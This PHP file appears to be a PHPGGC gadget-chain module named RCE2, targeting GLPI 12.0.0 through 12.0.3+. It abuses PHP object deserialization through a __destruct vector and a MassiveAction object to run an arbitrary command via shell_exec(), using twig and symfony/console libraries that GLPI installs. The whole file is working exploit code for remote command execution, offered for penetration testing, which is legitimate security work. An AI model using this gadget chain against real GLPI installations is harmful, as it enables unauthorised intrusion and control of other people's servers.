<?php

namespace GadgetChain\GLPI;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '12.0.0 <= 12.0.3+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Uses twig/twig and symfony/console >= 7.3.5, which GLPI 12 installs.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \MassiveAction($parameters['command']);
    }
}
